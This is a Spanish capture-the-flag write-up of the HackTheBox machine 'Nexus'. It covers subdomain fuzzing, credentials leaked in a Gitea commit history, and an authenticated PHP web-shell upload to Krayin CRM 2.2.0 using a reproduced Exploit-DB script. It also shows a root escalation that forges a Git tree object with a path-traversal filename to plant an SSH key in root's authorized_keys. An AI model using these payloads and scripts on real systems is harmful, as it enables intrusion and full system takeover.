---
tipo: writeup
plataforma: HackTheBox
creador: 7u9y
dificultad: Fácil
so: Linux
estado: Completado
---

## Resumen ejecutivo

La máquina expone dos servicios: SSH (puerto 22, OpenSSH 9.6p1 sobre Ubuntu) y HTTP (puerto 80, nginx 1.24.0), que redirige al dominio `nexus.htb`. El vector de acceso inicial parte de la enumeración web: el sitio principal revela un correo de contacto (`j.matthew@nexus.htb`) y, tras un fuzzing de subdominios, aparecen `billing.nexus.htb` y `git.nexus.htb`. Este último aloja una instancia de Gitea con un repositorio (`krayin-docker-setup`) cuyo historial de commits filtra, en una versión anterior del archivo `.env`, la contraseña de la base de datos (`N27xh!!2ucY04`). Combinando esta credencial con el correo encontrado en el sitio principal se logra acceder al panel de administración de Krayin CRM en `billing.nexus.htb`. La versión de Krayin (2.2.0) es vulnerable a una ejecución remota de código autenticada (`CVE-2026-38526`) mediante subida de archivos PHP en el endpoint `/admin/tinymce/upload`, explotada con un script público de Exploit-DB, lo que permite ejecutar comandos como `www-data` y obtener una reverse shell. En la post-explotación se identifica el usuario `jones` en `/etc/passwd` y se recupera su contraseña desde otro archivo `.env` del proyecto Krayin. La escalada de privilegios se logra enumerando los timers de `systemctl`, donde se descubre un servicio ejecutado como `root` (`gitea-template-sync.service`) que sincroniza repositorios de Gitea marcados como plantilla leyendo sus objetos Git (`ls-tree`/`cat-file`) sin validar las rutas relativas; aprovechando esta falta de validación (una vulnerabilidad de tipo *path traversal* en objetos Git, o "Git Slip") se crea un repositorio plantilla malicioso con un objeto *tree* manipulado que apunta, mediante saltos de directorio, al archivo `authorized_keys` de `root`, logrando inyectar una clave SSH propia y obtener acceso como `root`. La dificultad **Fácil** asignada se corresponde con una cadena de enumeración directa (vhosts, subdominios, historial de Git) y la explotación de una CVE pública documentada, si bien la escalada final requiere comprender y construir manualmente objetos internos de Git.

| Creador | Nombre de la máquina | Dificultad | Plataforma |
| --- | --- | --- | --- |
| 7u9y | Nexus | Fácil | HTB |

## Hosts discovery (descubrimiento de hosts)

![](imagenes/1.png)

## Enumeración

```bash
# Nmap 7.991 scan initiated Mon Nov  2 19:38:19 2026 as: /usr/lib/nmap/nmap -p 22,80 -sCV -sS -Pn -vvv -oN nmap.txt -oX nmap.xml 10.129.234.54
Nmap scan report for 10.129.234.54
Host is up, received user-set (0.17s latency).
Scanned at 2026-11-02 19:38:20 -03 for 12s

PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 63 OpenSSH 9.6p1 Ubuntu 3ubuntu13.16 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 0c:4b:d2:76:ab:10:06:92:05:dc:f7:55:94:7f:18:df (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBN9Ju3bTZsFozwXY1B2KIlEY4BA+RcNM57w4C5EjOw1QegUUyCJoO4TVOKfzy/9kd3WrPEj/FYKT2agja9/PM44=
|   256 2d:6d:4a:4c:ee:2e:11:b6:c8:90:e6:83:e9:df:38:b0 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIH9qI0OvMyp03dAGXR0UPdxw7hjSwMR773Yb9Sne+7vD
80/tcp open  http    syn-ack ttl 63 nginx 1.24.0 (Ubuntu)
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-title: Did not follow redirect to http://nexus.htb/
|_http-server-header: nginx/1.24.0 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Read data files from: /usr/share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Mon Nov  2 19:38:32 2026 -- 1 IP address (1 host up) scanned in 13.34 seconds

```

| Vector | Servicio (Puerto) | Versión                           | Qué permite | Qué intentar | Notas |
| ------ | ----------------- | ---------------------------------- | ----------- | ------------ | ----- |
| 1      | ssh (22)          | OpenSSH 9.6p1 Ubuntu 3ubuntu13.16  |             |              |       |
| 2      | http (80)         | nginx 1.24.0                       |             |              |       |

### HTTP

Para poder acceder al sitio web de la máquina debemos añadir un dominio a nuestro archivo `/etc/hosts`

```bash
127.0.0.1   localhost
127.0.1.1   navi.navi   navi
10.129.234.54 nexus.htb
```

Al entrar al sitio nos topamos con lo que parece ser una compañía eléctrica

![](imagenes/2.png)

Si bajamos un poco podemos ver que están haciendo una invitación a su equipo de trabajo, en la cual encontramos el correo de la persona encargada, el cual es **`j.matthew@nexus.htb`**

![](imagenes/3.png)

Luego de investigar un poco más la página y no obtener resultados con el _descubrimiento de archivos_, decido enumerar **subdominios**; de esta forma es como me encuentro con los siguientes subdominios:

```bash
 :: Method           : GET
 :: URL              : http://nexus.htb
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt
 :: Header           : Host: FUZZ.nexus.htb
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response size: 154
________________________________________________

billing                 [Status: 302, Size: 390, Words: 60, Lines: 12, Duration: 342ms]
git                     [Status: 200, Size: 14472, Words: 1195, Lines: 242, Duration: 313ms]
```

### git.nexus.htb

Al entrar al subdominio **git** podemos ver un servicio gitea, este servicio solo posee un repositorio llamado **krayin-docker-setup** el cual contiene los siguientes archivos:

```bash
.rw-rw-r-- tomas tomas 1.1 KB Mon Nov  2 20:13:16 2026 .env
drwxrwxr-x tomas tomas 4.0 KB Mon Nov  2 20:13:23 2026 .git
.rw-rw-r-- tomas tomas 1.1 KB Mon Nov  2 20:13:16 2026 docker-compose.yml
.rw-rw-r-- tomas tomas 1.0 KB Mon Nov  2 20:13:16 2026 documents
```

Estos archivos corresponden al servicio situado en el otro subdominio (billing); esto se determinó a través de la siguiente línea en el archivo `.env`:

```bash
APP_URL=http://billing.nexus.htb
```

## Acceso al panel de krayin

Si revisamos un poco más el repositorio antes de pasar a **billing.nexus.htb**, podremos ver que este tiene 2 commits:

![](imagenes/4.png)

Dentro de uno de estos 2 commits podremos ver que se eliminó la contraseña de la base de datos (_DB_PASSWORD_), la cual era **`N27xh!!2ucY04`**

![](imagenes/5.png)

Es de esta forma como nos hacemos de una credencial potencialmente útil

### billing.nexus.htb

Al entrar a **`billing.nexus.htb`** podemos toparnos con un inicio de sesión en el cual nos pide un correo y contraseña.

![](imagenes/6.png)

Previamente fuimos capaces de identificar el correo **`j.matthew@nexus.htb`** el cual calza perfecto con el panel de inicio de sesión, aparte de eso tenemos la credencial **`N27xh!!2ucY04`**.
Al probar estas credenciales en el panel de login podemos conseguir acceso al panel de administración de **krayin**

![](imagenes/7.png)

## Explotación

Al querer entrar a ver el perfil de `james` me percato de que muestra una versión, siendo la 2.2.0

![](imagenes/8.png)

Al investigar un poco más sobre esta versión, me encuentro con que tiene una vulnerabilidad **`RCE`** (_CVE-2026-38526_) a través de una subida de archivos PHP, explotando el endpoint `/admin/tinymce/upload`.

El primer paso es iniciar sesión en krayin con un usuario y contraseña válida, para luego enviar una petición por `POST` hacia el endpoint `/admin/tinymce/upload` de la siguiente forma:

```bash
POST /admin/tinymce/upload HTTP/1.1
Host: <target>
Cookie: <authenticated session>
Content-Type: multipart/form-data; boundary=--boundary

----boundary
Content-Disposition: form-data; name="file"; filename="payload.php"
Content-Type: image/jpeg

<?php system($_GET['cmd']); ?>
----boundary--
```

Después de esto, el servidor devolverá una respuesta en `JSON` con la dirección del archivo, algo como esto:

```bash
{
  "location": "/storage/media/uploads/payload.php"
}
```

Luego de esto podremos ejecutar código arbitrario en la máquina víctima

Para explotar esta vulnerabilidad, opté por usar el siguiente script en **Python**, el cual encontré en [ExploitDB](https://www.exploit-db.com/exploits/52629)

```python
# Exploit Title:   Krayin CRM v2.2.x - Authenticated Remote Code Execution
# Date: 07/05/2026
# Exploit Author: Diamorphine
# Vendor Homepage: https://krayincrm.com
# Software Link: https://github.com/krayin/laravel-crm
# Version: 2.2.x
# Tested on: Debian
# CVE : CVE-2026-38526

import asyncio
import httpx
from urllib.parse import * 
import argparse
from bs4 import BeautifulSoup
import json


async def main(url, user, password, file):
    async with httpx.AsyncClient(verify=False) as client:
        url_login = urljoin(url, "/admin/login")
        upload_url = urljoin(url, "/admin/tinymce/upload")
        get_tokens = await client.get(url=url_login)
        soup = BeautifulSoup(get_tokens.text, 'html.parser')
        _token = soup.find('input').get('value')
     
        login_data = {
            "_token": _token,
            "email": user,
            "password": password
        }

        login_r = await client.post(url=url_login, data=login_data)
        xsrf_token = login_r.cookies.get("XSRF-TOKEN")
        headers = {
            "X-XSRF-TOKEN": unquote(xsrf_token)
        }

        with open(file, 'rb') as o_file:
            r = await client.post(url=upload_url, files={"file": (o_file.name, o_file, "image/jpeg")}, headers=headers)
            if r.status_code == 200:
                exploit_url = r.json().get('location')
                print(f'[+] File uploaded successfully.\nPath to file: {exploit_url}')
            else:
                print('[-] File not uploaded.')

parser = argparse.ArgumentParser(description="Exploit for CVE-2026-38526, authenticated file upload.")

parser.add_argument('-t', '--target', required=True, help="Target url. E.g. http://127.0.0.1")
parser.add_argument('-u', '--user', required=True, help="Email.")
parser.add_argument('-p', '--password', required=True, help="Password.")
parser.add_argument('-f', '--file', required=True, help="File to upload (/home/user/shell.php).")

args = parser.parse_args()

if __name__ == '__main__':
    asyncio.run(main(args.target, args.user, args.password, args.file))
```

El script fue exitoso, proporcionándonos la ruta en la que se ubica el archivo, con el cual ahora podremos comenzar a ejecutar comandos en la máquina víctima

```bash
❯ python3 exploit.py -t "http://billing.nexus.htb/" -u "j.matthew@nexus.htb" -p 'N27xh!!2ucY04' -f payload.php 
[+] File uploaded successfully.
Path to file: http://billing.nexus.htb/storage/tinymce/32ea60f0a5b6a53ad7c3c1da6f685e33.php
```

```bash
❯ curl -X GET "http://billing.nexus.htb/storage/tinymce/32ea60f0a5b6a53ad7c3c1da6f685e33.php?cmd=whoami"
www-data
```

## Post Explotación

Para ganar acceso al sistema decidí subir una `reverse shell` para no complicarme

```bash
www-data@nexus:~$ whoami ; hostname -I
www-data
10.129.234.54
```

## Escalada de privilegios

Lo primero que hice fue leer el `/etc/passwd` en busca de usuarios, es de esta forma como veo un usuario llamado **`jones`**

```
jones:x:1000:1000:,,,:/home/jones:/bin/bash
```

Luego de buscar durante un tiempo cosas relevantes para escalar privilegios y no encontrar nada, decido revisar el directorio en el que se alojan los archivos de la web de krayin; es de esta forma como, en un archivo `.env`, me encuentro con la siguiente contraseña `y27xb3ha!!74GbR`

Con esta contraseña consigo iniciar sesión como el usuario jones

```bash
jones@nexus:/var/www/krayin$ whoami ; hostname -I
jones
10.129.234.54 
```

### Listar systemctl timers

Luego de buscar por bastante tiempo cuál era el siguiente paso y no descubrir nada, decidí leer el writeup oficial para saber cómo proseguir. De esa forma fue como supe que debía listar los `timers` de `systemctl`

Para listar los `timers` hay que usar el siguiente comando:

```bash
systemctl list-timers
```

Al hacerlo podemos ver el siguiente `timer`, el cual está relacionado con el servicio gitea que tiene la web

```
jones@nexus:~$ systemctl list-timers
NEXT                            LEFT LAST                              PASSED UNIT                           ACTIVATES
--------------------------------------------------------------------------------------------------------------------------                      
Sat 2026-11-07 20:05:57 UTC       8s Sat 2026-11-07 20:04:57 UTC      51s ago gitea-template-sync.timer      gitea-template-sync.service
```

Al examinar este `timer` podemos ver el siguiente contenido:

```bash
jones@nexus:~$ cat /etc/systemd/system/gitea-template-sync.timer
[Unit]
Description=Run Gitea template sync every minute

[Timer]
OnBootSec=1min
OnUnitActiveSec=1min
Unit=gitea-template-sync.service

[Install]
WantedBy=timers.target
```

Para ver en detalle lo que ejecuta debemos ver el archivo de servicio asociado llamado `gitea-template-sync.service`

```bash
jones@nexus:~$ systemctl cat gitea-template-sync.service
# /etc/systemd/system/gitea-template-sync.service
[Unit]
Description=Sync Gitea templates
After=network-online.target

[Service]
Type=oneshot
User=root
ExecStart=/usr/bin/python3 /etc/gitea/template-sync.py
TimeoutStartSec=50s
```

De esta forma podemos ver que ejecuta un script llamado **`template-sync.py`**; al leer este script podemos ver lo siguiente:

```python
import os
import sys
import json
import subprocess
import time
import urllib.request

GITEA_URL = "http://localhost:3000"
REPO_ROOT = "/var/lib/gitea/data/gitea-repositories"
STAGING_DIR = "/home/git/template-staging"
LOG_FILE = "/var/log/template-sync.log"

def log(msg):
    ts = time.strftime("%Y-%m-%d %H:%M:%S")
    line = "[%s] %s" % (ts, msg)
    print(line, flush=True)
    try:
        os.makedirs(os.path.dirname(LOG_FILE), exist_ok=True)
        with open(LOG_FILE, 'a') as f:
            f.write(line + '\n')
    except:
        pass

def load_config():
    config = {}
    for path in ['/etc/gitea/template-sync.conf', '/opt/forge/app/.env']:
        try:
            with open(path) as f:
                for line in f:
                    line = line.strip()
                    if line and not line.startswith('#') and '=' in line:
                        k, v = line.split('=', 1)
                        config[k.strip()] = v.strip()
        except:
            pass
    return config

def get_token():
    cfg = load_config()
    return cfg.get('GITEA_API_TOKEN')

def get_template_repos(token):
    url = "%s/api/v1/repos/search?limit=50" % GITEA_URL
    req = urllib.request.Request(url, headers={
        'Authorization': 'token %s' % token
    })
    try:
        with urllib.request.urlopen(req) as resp:
            data = json.loads(resp.read())
            repos = data.get('data', data) if isinstance(data, dict) else data
            return [r for r in repos if r.get('template', False)]
    except Exception as e:
        log("API error: %s" % e)
        return []

def sync_template(repo_info):
    owner = repo_info['owner']['login']
    name = repo_info['name'].lower()
    bare_path = os.path.join(REPO_ROOT, owner, "%s.git" % name)
    stage_path = os.path.join(STAGING_DIR, owner, name)

    if not os.path.isdir(bare_path):
        log("  repo not found: %s" % bare_path)
        return

    # Read tree entries from the bare repository
    try:
        GIT = ['git', '-c', 'safe.directory=*']
        result = subprocess.run(
            GIT + ['ls-tree', '-r', 'HEAD'],
            cwd=bare_path,
            capture_output=True, text=True, timeout=10
        )
        if result.returncode != 0:
            log("  ls-tree failed: %s" % result.stderr.strip())
            return
    except Exception as e:
        log("  ls-tree error: %s" % e)
        return

    entries = []
    for line in result.stdout.strip().split('\n'):
        if not line:
            continue
        parts = line.split('\t', 1)
        if len(parts) != 2:
            continue
        meta, filepath = parts
        mode, objtype, objhash = meta.split()
        if objtype == 'blob':
            entries.append((mode, objhash, filepath))

    if not entries:
        log("  no files in template")
        return

    # Extract files to staging directory
    for mode, objhash, filepath in entries:
        target = os.path.join(stage_path, filepath)
        target_dir = os.path.dirname(target)

        try:
            os.makedirs(target_dir, exist_ok=True)
            GIT = ['git', '-c', 'safe.directory=*']
            cat_result = subprocess.run(
                GIT + ['cat-file', 'blob', objhash],
                cwd=bare_path,
                capture_output=True, timeout=10
            )
            if cat_result.returncode != 0:
                continue

            with open(target, 'wb') as f:
                f.write(cat_result.stdout)

            if mode == '100755':
                os.chmod(target, 0o755)
            else:
                os.chmod(target, 0o644)

            log("  synced: %s" % filepath)
        except Exception as e:
            log("  error syncing %s: %s" % (filepath, e))

def main():
    log("Template sync starting")

    token = get_token()
    if not token:
        log("No API token found")
        sys.exit(1)

    templates = get_template_repos(token)
    log("Found %d template repo(s)" % len(templates))

    for repo in templates:
        name = repo['full_name']
        log("Syncing template: %s" % name)
        sync_template(repo)

    log("Template sync complete")

if __name__ == '__main__':
    main()
```

Revisando el código del script, este busca repositorios marcados como **plantilla** (`template`) en Gitea y procesa sus archivos leyendo los blobs mediante comandos de Git (`ls-tree` y `cat-file`), extrayéndolos a un directorio temporal sin validar adecuadamente las rutas relativas.

#### Explotación por Path Traversal en Git (Git Slip)

Dado que el script procesa los árboles de Git directamente a nivel de objetos, podemos aprovechar una vulnerabilidad de *Path Traversal* (Git Slip) creando un repositorio local donde inyectemos manualmente un objeto de tipo *tree* que apunte al archivo `authorized_keys` del usuario `root`.

Para crear el repositorio vamos a usar la cuenta de gitea de `jones` (esta tiene la misma contraseña que su usuario); deberemos llamar al repositorio “rce” y marcar la opción `Template`

![](imagenes/9.png)

Luego copiaremos el repositorio

```
$ cd /tmp
$ git clone http://jones:'y27xb3ha!!74GbR'@git.nexus.htb/jones/rce.git
```

1. **Generación del par de claves SSH:**

```bash

ssh-keygen -t rsa -b 4096 -N "" -f ./id_rsa_lab

```

2. **Creación del objeto blob con la clave pública:**

```bash
git hash-object -w id_rsa_lab.pub
# Hash obtenido: f20fbcf1e981b5b3d622b0be430f3cf429980253
```

3. **Construcción manual del objeto Tree con Path Traversal (`../../../../../`):**

Utilizamos un script en Python para empaquetar el árbol directamente en la base de datos local de Git (`.git/objects/`), evitando que los comandos estándar de Git bloqueen las rutas con `..`:

```python
python3 -c '
import os
import hashlib
import zlib
mode = b"100644"
name = b"../../../../../root/.ssh/authorized_keys"
sha = bytes.fromhex("f20fbcf1e981b5b3d622b0be430f3cf429980253")
tree_content = mode + b" " + name + b"\x00" + sha
header = b"tree " + str(len(tree_content)).encode() + b"\x00"
full_object = header + tree_content
tree_hash = hashlib.sha1(full_object).hexdigest()
print("Hash del arbol calculated:", tree_hash)
compressed = zlib.compress(full_object)
obj_dir = os.path.join(".git", "objects", tree_hash[:2])
obj_file = os.path.join(obj_dir, tree_hash[2:])
os.makedirs(obj_dir, exist_ok=True)
with open(obj_file, "wb") as f:
f.write(compressed)
'
```

4. **Creación del commit y subida a Gitea:**

```bash
COMMIT_HASH=$(git commit-tree 66aa7b388bd1f161825d22d4396a5350f743dfcd -m "add root ssh key with 5 traversals")
git update-ref refs/heads/main $COMMIT_HASH
git remote add origin http://jones:'y27xb3ha!!74GbR'@git.nexus.htb/jones/rce.git
git push -u origin main --force
```

#### Conexión como Root

Ajustamos los permisos de nuestra clave privada y nos conectamos vía SSH a la máquina víctima:

```bash
chmod 600 id_rsa_lab
ssh -i id_rsa_lab root@localhost
```

Con esto conseguimos acceso total al sistema como el usuario **`root`**:

```bash
root@nexus:~# whoami ; hostname
root
nexus
```
